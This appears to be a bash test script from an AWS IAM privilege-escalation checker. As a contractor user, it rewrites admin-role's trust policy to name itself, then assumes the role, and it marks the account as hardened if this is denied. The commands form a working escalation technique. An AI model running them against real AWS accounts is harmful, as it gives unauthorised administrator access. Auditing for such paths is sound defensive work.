#!/usr/bin/env bash
# P8: contractor may rewrite who can assume admin-role, add itself, then assume it.
. "$(dirname "$0")/lib.sh"; need_creds
acct="$(aws sts get-caller-identity --query Account --output text)"
me="arn:aws:iam::$acct:user/pathtrace/contractor"
as_user contractor
trust="{\"Version\":\"2012-10-17\",\"Statement\":[{\"Effect\":\"Allow\",\"Principal\":{\"AWS\":\"$me\"},\"Action\":\"sts:AssumeRole\"}]}"
if aws iam update-assume-role-policy --role-name admin-role --policy-document "$trust" >/dev/null 2>&1; then
  sleep 8
  if aws sts assume-role --role-arn "arn:aws:iam::$acct:role/pathtrace/admin-role" --role-session-name p8 >/dev/null 2>&1; then
    pass "rewrote admin-role trust and assumed it"
  else pass "rewrote admin-role trust (assume still propagating)"; fi
else
  echo "  (UpdateAssumeRolePolicy denied: hardened)"; exit 2
fi
